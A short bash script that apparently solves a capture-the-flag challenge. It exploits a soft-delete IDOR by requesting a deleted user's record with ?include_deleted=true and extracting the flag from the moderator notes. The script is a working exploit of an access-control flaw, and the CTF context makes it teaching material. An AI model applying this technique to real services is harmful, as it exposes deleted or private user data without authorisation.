#!/usr/bin/env bash
# boro-senpai 3 — AobaNet soft-delete IDOR.
# /api/user/<username> serves JSON; active users have "status":"active".
# The deleted actress (Mai Sakurajima, Aobuta) returns 404 normally, but the
# server still retains the record and exposes it via ?include_deleted=true.
# The flag is in the moderator notes field of the soft-deleted account.
set -euo pipefail
BASE="https://5l24ruh9miuo.boroctf.com"
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
curl -s -A "$UA" --max-time 20 \
  "$BASE/api/user/mai-sakurajima?include_deleted=true" \
  | python3 -c 'import sys,json,re; d=json.load(sys.stdin); print(re.search(r"boroCTF\{[^}]*\}", d["mod_notes"]).group(0))'
